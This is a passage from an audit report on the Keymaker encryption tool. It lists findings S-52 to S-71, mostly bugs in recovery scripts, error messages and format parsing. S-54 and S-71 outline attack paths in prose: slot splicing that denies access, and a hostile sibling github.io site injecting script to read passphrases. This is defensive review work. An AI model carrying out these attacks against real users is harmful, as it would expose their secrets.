A user pastes a v1 or IttyBitz text backup that picked up an NBSP or lost a character in transit. No key derivation runs, the password is never tested, and the app says the password may be incorrect. They retype a correct password instead of fetching another copy of the text.

**Suggested fix**

Catch the decode failure in the text path and throw the same typed 'not intact, nothing was tried against your password' KeymakerError the file path uses. Consider stripping the keym-text IGNORABLE set before decoding so Unicode whitespace does not break a v1 paste.

**Prior record**

docs/reports/REVIEW-2026-10-22.md item 2.3 (lines 59-60: atob's InvalidCharacterError and dearmorKeym2's plain Error collapse to the password message; PR #267 fixed paper parts and self-extract pages only); docs/reports/REVIEW-2026-11-10.md line 59 ("Read and decode failures are reported as a wrong password (October 2.3)"). File mode is now fixed at shared.ts:672-693; the paste path at use-encryptor-state.ts:2846-2851 is still open.

### S-52

**keym.py refuses KEYM1 text that the web app opens (UTF-8 BOM, stripped base64 padding, UTF-16)**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `reference/keym.py:447`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

read_container() decodes the input as UTF-8 and calls str.strip(), which does not remove U+FEFF. A file saved by Windows Notepad as 'UTF-8 with BOM' therefore fails the raw[:6] == 'KEYM1:' test (line 439), fails the startswith test (line 450), and the BOM character then makes base64.b64decode(validate=True) raise (line 454). UTF-16 text fails at the decode (line 447). Separately, validate=True requires '=' padding, while the browser's atob (shared.ts:73) accepts unpadded input, so a blob whose trailing '=' was trimmed opens in the app and not in the recovery tool. The app strips the BOM in both paths (shared.ts:671 and JS trim() at use-encryptor-state.ts:2825). keym2.py handles this via its IGNORABLE set (keym2.py:409-416); keym.py, the tool an heir with a v1 backup runs, was not updated.

**How it plays out**

An heir on Windows opens the saved KEYM1: text in Notepad, saves it, and runs keym.py decrypt as docs/RECOVERY.md describes. The tool says 'input is neither a KEYM file nor KEYM1: base64 text' about an intact backup with the right password. The app would still open it, but the recovery kit exists for the case where the app is not available.

**Suggested fix**

Strip a leading U+FEFF (and ideally use the same IGNORABLE set as keym2.py) before the prefix test, re-pad the base64 to a multiple of four before decoding, and detect a UTF-16 BOM and decode accordingly or name it in the error. Add the three cases to keym.py's selftest.

**Prior record**

docs/reports/REVIEW-2026-11-10.md line 67 records the BOM case ("`keym.py` refuses `KEYM1:` text that starts with a UTF-8 BOM. Reviewer-confirmed.") and it is still unfixed. The unpadded-base64 and UTF-16 cases for keym.py are not recorded there; line 66 covers UTF-16 only for keym2.py's detect().

### S-53

**A stale paper-part reassembly can overwrite newer text in the Decrypt box**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `src/components/encryptor/use-encryptor-state.ts:1209`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The paper-part branch of handleTextSecretChange awaits decodePaperPartsAny (SHA-256 per part plus the fingerprint) before any setTextSecret, and neither compares against the latest input nor checks opSeqRef afterwards. The textarea is controlled, so a keystroke is not shown until the await resolves; two quick edits race and the slower, older reassembly can win; and a Wipe, lock or tab switch that lands during the await is followed by setTextSecret(armorKeym2(container)), which puts the container back into a form the user just cleared (or into the Encrypt field as plaintext to encrypt). handleQrImageFiles guards its own awaits with opSeqRef but then calls this function, which does not re-check. What is restored is ciphertext, not a secret, and the window is milliseconds for ordinary sets, so impact is bounded.

**How it plays out**

User pastes a multi-part set and immediately presses Wipe (or edits a character): the reassembled container armor appears in the box after the wipe, or the caret jumps and an earlier paste's result replaces the later text.

**Suggested fix**

As the earlier review proposed: setTextSecret(next) synchronously, keep the latest value in a ref, and apply the reassembled armor only if the ref still equals next and opSeqRef is unchanged.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:77-80 (item 7) records the controlled-textarea and keystroke-race part, with stale line numbers (:1034-1066) and a proposed fix that is not applied. The stale write after Wipe, lock or tab switch is not recorded there. A grep of docs/ROADMAP.md for paper-part and textarea terms found no entry tracking it.

### S-54

**Self-extracting page commits to the first slot that unwraps, so a spliced v2 slot makes a valid page unopenable**

- Kind. bug
- Severity. low / info
- Status. Recorded before, still open
- Location. `src/lib/keym-v2-selfextract.ts:436`
- Demonstrated by running code. no, code reading only
- Reported by 2 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

The embedded decryptor's slot walk is `for (var j = 0; j < slotCount && !masterKey; j++)` and, once any slot's AES-GCM unwrap succeeds, it stops and uses that master key for the payload. If the payload then fails to authenticate, the whole attempt fails with the generic message. The app's reader (src/lib/keym-v2.ts ~2930-2972) deliberately does the opposite: each unwrapped candidate is confirmed against the first chunk and discarded on failure ('A walk that committed to the first unwrap would reject a container that opens'). In v2 the slot AAD is the 8-byte core header plus the 48-byte slot prefix, and the v2 core header is identical across all AES containers, so a passphrase slot lifted from any other v2 container protected by the same password unwraps here to a foreign master key. v3 is not affected because container_id is in the core header and therefore in the slot AAD.

**How it plays out**

Someone with write access to a v2-era self-extracting page (or to the container before the page is made) places a slot from another v2 backup that uses the same password ahead of the genuine slot. The app and keym2.py still open the file through the genuine slot; the page reports 'the password is wrong or this file is damaged' for the correct password, sending the heir to retype a password that was never wrong. Denial of service only, and only for v2 containers; the armor remains recoverable with the other readers.

**Suggested fix**

After unwrapping a candidate, try the first chunk (nonceFor(0, sizes.length === 1)); on failure set masterKey = null and continue the walk, exactly as the app does. Requires updating SELF_EXTRACT_SCRIPT_SHA256.

**Prior record**

docs/reports/REVIEW-2026-11-10.md:86 (section 4 Polish, P3, open): "The embedded page reader commits to the first slot that unwraps. v2 only, denial of service." The same attack is described for the app reader in scripts/keymaker-regression.mts:1035-1054 and src/lib/keym-v2.ts:2925-2931.

### S-55

**Passkey enrolment leaves an orphaned passkey with no message when the encrypt is stopped or fails**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `src/components/encryptor/use-encryptor-state.ts:2589`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

On encrypt the credential is created and asserted (enrolPasskey, line 2585) before any container is written. Immediately after, `if (isStale()) return;` (2589) drops the operation silently, and any later failure in encryptViaWorker / encryptFileViaWorker / the save commit reaches the generic catch (3292-3319), which shows only 'Processing failed' or the save error and is suppressed entirely when stale. webauthn-prf.ts only emits the 'a passkey was created... safe to delete' sentence for failures inside enrolPasskey itself. In addition, navigator.credentials.create/get are called without an AbortSignal (webauthn-prf.ts:176, 273), so a Stop or mode switch cannot dismiss a ceremony already on screen; completing it after the operation is stale mints a credential nothing will use.

**How it plays out**

User enables Passkey quick access, taps twice, then presses Stop during the Argon2id derivation (or the worker/save fails). No backup exists, but a discoverable 'Keymaker vault' credential now sits on the authenticator with no explanation. Repeating this fills the passkey manager (hardware keys hold ~25 resident credentials) with indistinguishable Keymaker entries; at unlock the picker offers them and a wrong pick fails exactly like a wrong password. Deleting the wrong one while cleaning up removes passkey access to a real backup.

**Suggested fix**

Track 'a passkey was enrolled in this operation' and, on every exit that did not seal a container (stale return, thrown error), surface the orphan sentence from webauthn-prf.ts via a toast that is shown even when stale. Pass an AbortSignal to create()/get() and abort it from Stop/lock/mode switch.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:172 (verified P3 item 2, filed P2; older line numbers :2271/:2799) and :506 (listed in the day-60 ship list as "the orphaned passkey"). Still unfixed in the current code. The non-stale failure path and the missing AbortSignal are not recorded there.

### S-56

**A contention-inflated KDF calibration lowers Argon2id memory below the 64 MiB default without confirmation**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `src/lib/kdf-calibration.ts:195`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

calibrateArgon2 fits a line through two timings (8 MiB and 32 MiB, each the minimum of two runs, crypto-worker.ts:349-362). Noise on the 32 MiB point alone steepens the slope and drives the solved memory down; anything under 19 MiB is clamped to the floor and labelled 'memory-floor'. runCalibration (use-encryptor-state.ts:336-339) then writes that value straight into the memory slider. Only a non-positive slope is rejected as noise; an implausibly steep one is trusted. The result stays inside the write policy (19 MiB, time cost 2 or more), so this is a strength reduction of roughly 3x in attacker memory cost relative to the default, not a break.

**How it plays out**

A user on a capable laptop clicks 'Calibrate for this device' while the machine is busy (another tab, thermal throttle, a backgrounded tab). Example with real timings low=20 ms: if both 32 MiB runs land at about 500 ms instead of about 70 ms, the fit gives slope 0.0195 ms/KiB and intercept -140 ms, which solves to about 23 MiB for a 1 s budget at t=3; slightly worse noise gives the 19 MiB floor. The note reads '19 MiB, the minimum. This device needs about X s', which presents a measurement artefact as a device fact, and every container sealed afterwards in that session uses the lower setting.

**Suggested fix**

Never let calibration lower memory below the shipped default without an explicit user confirmation, or reject fits with a negative intercept / a slope far outside a plausible range and re-measure before accepting a result below the default.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:192 (item 19, marked [Unverified]). docs/ROADMAP.md records 2.5 KDF auto-calibration as shipped (line 122) but has no entry closing this item.

### S-57

**keym2.py decrypt answers a parts file, share, v1 container or KEYM1 text with "decryption failed"**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `reference/keym2.py:6789`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

detect() classifies `keym2-part`, `keym2-share`, `keym1-armor`, `ibtz` and `keym-binary-v1`, but unwrap_container only acts on audio, the self-extracting page and armor; everything else is returned unchanged at line 6789. `decrypt` then prompts for a password and parse_core_header raises the generic rejection. docs/FORMAT-V2-DESIGN.md §7 and §7.1 say a reader MUST report "this is a share, not a container" and "this is part i of n of a paper backup" instead of failing it as a corrupt container, so the reference is less conformant than its own spec here.

**How it plays out**

An heir holding scanned paper parts (or a v1 backup) runs `keym2.py decrypt --in parts.txt`, types the right password and is told `decryption failed`. They read that as a wrong password and retype it, when the fix is `join` first (or keym.py for v1).

**Suggested fix**

In unwrap_container, map the remaining detect() kinds to UsageErrors that name the artefact and the next command: parts -> `join`, share -> `--share`/`--shares-from`, v1 binary/KEYM1:/IBTZ -> keym.py. Do this before any password prompt.

**Prior record**

docs/reports/REVIEW-2026-11-10.md line 66 ("detect() knows a parts file, a shares file, uppercase KEYM2: or UTF-16 text, and the heir is still told 'decryption failed'. Reviewer-confirmed."). The finder also cites REVIEW-2026-10-22.md line 592 for the v1 case; I did not open that one.

### S-58

**keym2.py password prompt and encoding failures end in the "internal error" message**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `reference/keym2.py:6685`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

Two paths raise exceptions that main does not map. (a) getpass.getpass at 6685 raises EOFError when there is no controlling terminal and stdin is exhausted or was consumed as the container (`cat backup | keym2.py decrypt` from cron, ssh without a tty, a container shell), or on Ctrl-D. (b) build_kdf_input at 999 calls `.encode("utf-8")` on the password; a `--password` argument containing a byte that is not valid UTF-8 arrives as a lone surrogate and raises UnicodeEncodeError. This happens in slot_secret_for, outside the per-slot try. Both fall through to the catch-all at 7362.

**How it plays out**

An heir pipes the backup into the script from a non-interactive shell, or pastes a password copied from a legacy-encoded file. They get "this build hit an internal error it does not have a message for" instead of "no terminal to ask for the password; use --in" or "the password is not valid text". With no tty the prompt also falls back to echoing input.

**Suggested fix**

In resolve_password catch EOFError and raise UsageError explaining that no terminal was available (and that a container on stdin cannot be combined with a prompt). In build_kdf_input, or at the CLI boundary, catch UnicodeEncodeError and raise UsageError saying the password contains bytes that are not valid UTF-8.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:227 (section 3 item 54, EOF at the password prompt, marked Unverified; also mentioned at line 164); docs/reports/REVIEW-2026-11-10.md:89 ("prompt and encoding paths end in 'internal error' (October 3.54 and one new case)"). Still unfixed in the current tree.

### S-59

**keym2.py and keym.py cannot run at all without argon2-cffi, even for commands that need no Argon2id**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `reference/keym2.py:195`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

`from argon2.low_level import Type as Argon2Type, hash_secret_raw` is a module-level import in both recovery scripts (keym2.py:195, keym.py:37). Every subcommand therefore dies with a ModuleNotFoundError traceback when the C-extension wheel is missing, including the ones that need no key derivation (`inspect`, `join`, `split`, `extract`, `unpack-audio`) and decryption of PBKDF2 containers. The self-extracting page deliberately writes PBKDF2 'because ... Argon2id needs a WebAssembly module a page cannot count on carrying into 2040' (WALKTHROUGH step 8), and RECOVERY.md notes the wheels are 'platform-specific and would have to be chosen for a machine nobody can predict' and are not in the recovery kit. So the containers chosen for longevity still depend on a native Argon2 wheel being installable on the recovery machine, and the failure is a raw traceback rather than guidance.

**How it plays out**

An heir on an offline or future machine has Python and `cryptography` (commonly a distro package) but cannot install argon2-cffi (no network, no wheel for the platform). They run the documented `python3 keym2.py inspect --in backup.keym` or `decrypt --in backup.html` for a PBKDF2 self-extract backup and get only `ModuleNotFoundError: No module named 'argon2'`; the PBKDF2 backup that needs no Argon2 cannot be opened or even inspected with the reference tool.

**Suggested fix**

Import argon2 lazily inside the Argon2id derivation path and raise a UsageError naming the missing library and the pip command only when a slot actually needs Argon2id; let inspect/join/extract/unpack-audio and PBKDF2 decrypts run with `cryptography` alone. Add a recovery_test case that runs with argon2 made unimportable.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:224 (item 51, marked [Unverified], cites ROADMAP 9.5 for the same offline failure), :258, and :501 (the lazy argon2 import listed under Bet 2). Not implemented in either script as of HEAD.

### S-60

**App refuses on decrypt passwords the reference accepts (over 1,024 UTF-16 units or containing NUL)**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `src/lib/keymaker-crypto.ts:743`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

validatePassword (keymaker-crypto.ts:739-749, MAX_PASSWORD_LENGTH at line 139) throws password-invalid for a password longer than 1,024 UTF-16 code units or containing U+0000, and is applied on the decrypt path as well as encrypt. reference/keym2.py imposes neither limit, and the KEYM v2 format itself has no such bound. A container written by keym2.py (or any conforming writer) with such a password is valid and opens in the reference but can never be opened in the app, and the app reports an invalid password rather than a wrong one.

**How it plays out**

A user or script creates a container with keym2.py using a long generated secret (for example a 2,000-character passphrase or a binary-ish token containing NUL). The web app refuses the password before attempting any slot, so the container is unopenable there. No confidentiality impact; it is an interoperability/availability divergence between the two implementations.

**Suggested fix**

Either lift the limits on the read path only (keep them for writers), or write the limits into FORMAT-V2-DESIGN.md and enforce them in keym2.py so both refuse identically.

**Prior record**

docs/reports/REVIEW-2026-10-22.md item 6 (line 72, also line 529; it says finder and verifier reproduced it with a 1025-character password); docs/reports/REVIEW-2026-11-10.md line 64 and line 133 (open question: cap length and ban NUL on write only, recommendation yes). Still present at HEAD.

### S-61

**HOW-IT-WORKS.md presents the frozen v1 construction as the current pipeline**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `docs/HOW-IT-WORKS.md:127`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

Sections 2-8 describe v1 as 'the' Keymaker pipeline: the KDF output is the master key (no envelope, :143), key material is 'password bytes followed by key file bytes' (:135, :167 - the KM-05 ambiguity v2 removed by hashing the key file under keymaker.v2.keyfile, keym-v2.ts:830-870), salts are 16/32 bytes with header nonces (:137, :241-262), chained subkeys use info 'keymaker-aes'/'keymaker-chacha' (:214-215; code uses keymaker-v2-aes / keymaker-v2-chacha, keym-v2.ts:283-284), text is prefixed KEYM1: (:271), 'every byte' of the header is AAD (:278 - false for v2+, where slot_count is in no AAD and the slot table is only MAC-reported), and format dispatch rejects any version other than 0x01 as 'newer format' (:326-327) while KEYM2_VERSION is v3 (keym-v2.ts:126). The document is linked from the README as the explanation of how the tool works; someone writing an independent recovery tool or assessing the design from it would implement or evaluate the wrong construction.

**How it plays out**

A heir's technical helper, or an auditor, follows HOW-IT-WORKS to reason about or re-implement decryption for a current backup: derives the key from password||keyfile and treats it as the AEAD key, and concludes the file is corrupt or the password wrong. Conversely a reader is told the whole header is authenticated by the AEAD, which hides the slot-table exposure v3 exists for.

**Suggested fix**

Do what REVIEW-2026-10-22 E2 proposed: cut sections 2-9 (or banner them as 'KEYM v1, frozen, read-only') and point to FORMAT-V2/V3/V4-DESIGN for the current construction; add the doc to an executable gate so it cannot drift again.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:107-109 (finding 13, settled P2), :268 and :317 (enabler E2: cut HOW-IT-WORKS sections 2-9 and gate the remainder), :477; also docs/reports/REVIEW-2026-11-10.md:80 (stale counts and version lists). Still open: the file is unchanged in the cited respects.

### S-62

**webcryptoProfileViolations reports no violations for containers the page rejects**

- Kind. bug
- Severity. info
- Status. New
- Location. `src/lib/keym-v2-selfextract.ts:108`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The writer-side policy check validates only the core header (parseKeym2CoreHeader) and then walks slots using the raw slot_count byte. It never bounds slot_count to 1..8, never checks that the container is at least payloadOffset + 16 bytes, and silently `break`s when a record is short. A container whose first slot is a PBKDF2 passphrase slot therefore yields an empty reasons list, and embedSelfExtract/buildSelfExtractingPage emit a page, even when slot_count is 9..255 or the payload is missing. The embedded decryptor then throws 'bad slot count' / 'too short' (lines 427-429) and the page can never open. The Python twin goes through parse_container (keym2.py ~715-726), which enforces both checks, so the two implementations disagree about which containers may be embedded - contrary to the bridge's own stated invariant that 'an empty list must mean the page will actually open' (reference/bridge.mts:481-483).

**How it plays out**

Not reachable from the UI, where the component is only fed the container the app just wrote. Reachable through non-UI callers of buildSelfExtractingPage (reference/bridge.mts `selfextract`/`profile`, fixture and regression scripts, any future caller such as a re-export of an imported container): a truncated or malformed container is turned into a self-extracting page that looks valid, is declared in-profile, and fails for every password. Because the parity gate compares pages built from well-formed containers only, the TS/Python disagreement is invisible to it.

**Suggested fix**

In webcryptoProfileViolations, apply the same head checks the reader applies (slot count 1..KEYM2_MAX_SLOTS, total length >= payloadOffset + tag, valid chunk geometry) and return 'this is not a KEYM v2 container' when they fail; add a conformance case that hands both implementations a slot_count=9 and a truncated container.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-63

**Carrier header fields are copied unvalidated into the written WAV**

- Kind. bug
- Severity. info
- Status. New
- Location. `src/lib/audio-stego.ts:271`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

parseWavToPcm16 only requires `channels >= 1` (line 234) and never validates sampleRate, or that the sample count is a multiple of the channel count. writePcm16Wav writes these straight back: `byteRate = sampleRate * channels * 2` through setUint32 and `channels * 2` through setUint16 (lines 271-282), both of which wrap silently. The app and keym2.py ignore these fields when reading, so the payload still round-trips; the failure is that the produced file is not a valid WAV for other software.

**How it plays out**

A carrier WAV with a wrong or hostile fmt chunk (sampleRate 0, or a channel count above 32767) yields a keymaker-audio.wav whose blockAlign and byteRate are wrong. Players may refuse it or mis-play it, contradicting the "It plays normally" toast. A user who checks the backup by playing it could then discard a good carrier. The secret is not lost.

**Suggested fix**

In parseWavToPcm16 (and the spec, Python first per the house order) refuse sampleRate 0 and implausible channel counts, or sanitise them in the writer; trim the samples to a whole number of frames.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-64

**Text-mode decrypt drops a leading UTF-8 BOM from the authenticated plaintext**

- Kind. bug
- Severity. info
- Status. New
- Location. `src/components/encryptor/use-encryptor-state.ts:3235`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The decrypted bytes are decoded with `new TextDecoder("utf-8", { fatal: true })`. `fatal` rejects malformed input (the KM-R08 intent), but with the default ignoreBOM=false the decoder still consumes a leading EF BB BF. The text shown, copied, and carried by startReseal (:1712-1715) into the new container is therefore three bytes shorter than what authenticated, with no notice. The stated rule in the comment above ('the plaintext authenticated, and then we broke it') is not fully met for this one case.

**How it plays out**

A container written by keym2.py (or File mode) from a text file saved with a BOM is opened in Text mode. The output and any re-sealed container omit the BOM. Harmless for seed phrases and passwords in practice, but the bytes are not what was sealed and a re-seal changes the plaintext without saying so.

**Suggested fix**

Pass `ignoreBOM: true` so the decoded string keeps U+FEFF and round-trips byte-exactly, or treat a BOM-prefixed payload like the non-UTF-8 case and hand over the raw bytes.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-65

**Inspector header peek fails for some armor line-wrap widths**

- Kind. bug
- Severity. info
- Status. New
- Location. `src/components/container-inspector.tsx:356`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The pane's peek for pasted text comes from use-encryptor-state.ts:3611-3616, which slices the first 1392 armor characters and dearmors them. The slice is sized for 64-column armor. dearmorKeym2 drops whitespace and fromBase64Url (keym-v2.ts:3115-3117) pads to a multiple of four; when the surviving character count is 1 mod 4 the padding is '===' and atob throws, the catch sets the peek to null, and parsePeek is never reached. The pane then shows its empty-state prompt ('Load a .keym file or paste a keym2: blob ...') although a valid container is in the field and unlocks normally. Only containers longer than 1392 armor characters are affected.

**How it plays out**

A keym2: blob that went through a mail client or editor re-wrapping at 72 columns (or any paste with irregular whitespace landing on the 1-mod-4 case) shows no header itemisation and no slot rows. Cosmetic, but the pane is the only pre-unlock description of the ways in.

**Suggested fix**

Strip ignorable characters first, then take the first 1368 base64url characters (a multiple of four covering 1024 bytes) before decoding; or truncate the stripped slice to a multiple of four.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-66

**Inspector itemises headers the readers reject, with the authenticated-table marker**

- Kind. bug
- Severity. info
- Status. New
- Location. `src/components/container-inspector.tsx:243`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

parsePeek reads slotCount straight from the count byte and loops until the peek runs out; it never applies the 1..KEYM2_MAX_SLOTS bound that parseKeym2Head (keym-v2.ts:543), keym2UnlockCost and inspectKeym2 all enforce. A file with a valid 8-byte core header and count 0 or 200 is therefore rendered as 'What you loaded', 'KEYM v3' with the green dot, '200 slots · ways in', up to eight or nine parsed rows and 'v3 authenticates the slot table on unlock', while every reader refuses it outright. No secret is at risk; the pane presents a structurally invalid file as a described container, contrary to its header comment that it parses 'with the same functions the unlock path trusts'.

**How it plays out**

A truncated or deliberately malformed .keym is handed to a user; the pane describes its ways in as if it were openable, and the failure only appears as a generic decryption error after a password attempt.

**Suggested fix**

Apply the same 1..KEYM2_MAX_SLOTS bound in parsePeek and render a distinct 'this header is not one a reader accepts' state instead of slot rows.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-67

**Lone surrogates in a password are handled differently by the app and the reference**

- Kind. bug
- Severity. info
- Status. New
- Location. `src/lib/keym-v2.ts:858`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

TextEncoder.encode replaces every unpaired UTF-16 surrogate with U+FFFD, so in keym-v2.ts:858 any two passwords differing only in which lone surrogate they contain produce the same KDF input. In reference/keym2.py:999, `.encode("utf-8")` on a str containing a surrogate raises UnicodeEncodeError, which is neither KeymError nor UsageError, so it escapes the CLI's handlers. A Python str gets lone surrogates from argv/environment bytes that are not valid UTF-8 (surrogateescape). Neither side rejects the input cleanly and the two disagree on the outcome.

**How it plays out**

A password pasted from a source that yields an unpaired surrogate (truncated emoji, some IME/clipboard paths) is accepted by the app and the container is written under a key derived from U+FFFD. The same string cannot be expressed to keym2.py at all; passing invalid UTF-8 bytes on the command line produces an internal error rather than a wrong-password or usage message. Impact is confined to malformed input; recovery still works by typing U+FFFD explicitly.

**Suggested fix**

Specify the behaviour in §4.1.1 and make both sides refuse: in TypeScript check `password.isWellFormed()` (or a surrogate regex) in the writers and readers and throw password-invalid; in keym2.py catch UnicodeEncodeError in build_kdf_input and raise UsageError. Add the case to the conformance verdict tables.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-68

**Reference aborts the slot walk on a wrong-length PRF output where the app skips the slot**

- Kind. bug
- Severity. info
- Status. New
- Location. `reference/keym2.py:2416`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

In slot_secret_for, the passkey branch wraps build_passkey_input in `except KeymError: return None` (keym2.py:2415-2418), but build_passkey_input raises UsageError for a PRF output that is not 32 bytes (keym2.py:1045-1046), and UsageError derives from Exception, not KeymError (classes at lines 490 and 509). The except clause is therefore dead and the error propagates out of the slot walk. The TypeScript returns null for the same condition (`if (secrets.prfOutput.length !== KEYM2_PRF_OUTPUT_LEN) return null;`, keym-v2.ts:1395) and continues to the next slot. With a container that has a passkey slot ahead of a passphrase slot, supplying a correct password together with a malformed PRF value opens in the app and fails with a usage error in the reference.

**How it plays out**

Only reachable when the caller supplies a PRF output of the wrong length alongside another valid secret, so the practical impact is a differing error path rather than a security issue. It is also a negative-control hazard of the kind CLAUDE.md warns about: a raise where the other side returns a verdict.

**Suggested fix**

Make the two agree: either catch UsageError in the passkey branch and return None (matching the TypeScript), or validate PRF length once at the API boundary in both implementations and delete the dead except clause. Add the case to containers_test.py's verdict table.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-69

**README says the built out/ can be opened from disk, contradicting its own file:// warning**

- Kind. bug
- Severity. info
- Status. New
- Location. `README.md:746`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

README line 746-747: '`npm run build` produces a fully static `out/` directory. Serve it from any static host, or open it from disk on a machine with no network connection.' (line 732 similarly lists 'a file on disk' and 'an unpacked release archive' as the root layout). But next.config sets no relative assetPrefix (line 104: `...(basePath ? { basePath, assetPrefix: basePath } : {})`), so a root build references its chunks as `/_next/...`. From a file:// URL those resolve against the filesystem root and never load -- exactly the failure README lines 419-427 describe for the release: 'The page still renders ... None of it is wired up, because no JavaScript loaded. It cannot encrypt anything, and it does not say so.' Line 732 is also wrong about the release archive, which release.yml builds with KEYMAKER_BASE_PATH=/Keymaker-v2 (.github/workflows/release.yml:224).

**How it plays out**

A user following the 'built from source' / air-gapped advice builds, copies out/ to an offline machine and double-clicks index.html as line 747 suggests. They get a convincing but inert page. No secret is exposed, but the recommended highest-assurance workflow dead-ends with no error, and the user may fall back to the hosted site.

**Suggested fix**

Remove 'or open it from disk' at line 747 and 'a file on disk' / 'an unpacked release archive' at line 732, and point to the local-serving recipe (python3 -m http.server) instead; or have the page detect file:// in a static inline script and say it must be served.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

### S-70

**rewrap_slot slot-type guard is skipped for a slot this build cannot parse**

- Kind. bug
- Severity. info
- Status. Partly recorded
- Location. `reference/keym2.py:2938`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The guard that stops a re-password from silently converting a non-passphrase slot (finding F8) is `existing is not None and existing.slot_type != SLOT_TYPE_PASSPHRASE and not replace_slot_type`. `_attemptable` returns None for an unknown slot type or a slot with reserved fields set, so for exactly the slots this build does not understand the guard does not fire and the record is overwritten with a passphrase slot without replace_slot_type=True. rewrap_slot is library-only (no CLI subcommand), so reach is limited to code built on the reference.

**How it plays out**

A container carries a slot of a future type at index 1. A caller using an older keym2.py runs rewrap_slot(container, 1, ...) intending slot 0 or simply mis-indexing; the future-type slot is replaced and every secret issued for it stops working, with no refusal.

**Suggested fix**

Treat `existing is None` like a non-passphrase slot: refuse unless replace_slot_type=True.

**Prior record**

F8 itself (the guard for known non-passphrase slot types) is recorded at docs/FORMAT-V2-DESIGN.md:2245-2261, docs/ROADMAP.md:286-288 and keym2.py:158-161. None of them mention the unparseable or unknown-type slot case, so this specific gap is not previously recorded.

### S-71

**On a shared github.io origin, CSP 'self' and the SKIP_WAITING scope check do not separate Keymaker from sibling project sites**

- Kind. vulnerability
- Severity. info
- Status. Partly recorded
- Location. `src/app/layout.tsx:105`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

`'self'` in a CSP is the origin, not the path, so `script-src 'self'` and `worker-src 'self'` allow any script hosted by any project site under 404secnotfound.github.io. The SKIP_WAITING guard (sw.js:186, `source.url.startsWith(self.registration.scope)`) is described in its comment as refusing a neighbour. A same-origin neighbour can open or frame a Keymaker page (the frame guard only hides it; scripts still run), has full DOM access to it, and can insert `<script src="/other-repo/x.js">`, which the CSP permits and which then posts SKIP_WAITING with an in-scope source URL. The same access lets it read typed input, write into the `keymaker-*` cache, or unregister the worker. The guard therefore stops accidents, not a hostile or XSS-compromised sibling site.

**How it plays out**

Requires script execution on another project site of the same account (an XSS in a sibling repo's page, or a compromised sibling). From there the attacker iframes /Keymaker-v2/, loads its own same-origin script into that document, and reads passphrases or replaces cached chunks. Not exploitable by an outside party without that foothold.

**Suggested fix**

The durable fix is a dedicated origin (custom domain or a user/organisation site with nothing else on it), as REVIEW-2026-10-22 already raises. Short of that, reword the sw.js comment so it does not claim protection from a hostile neighbour, and state in SECURITY docs that every site on the account's github.io origin is inside Keymaker's trust boundary.

**Prior record**

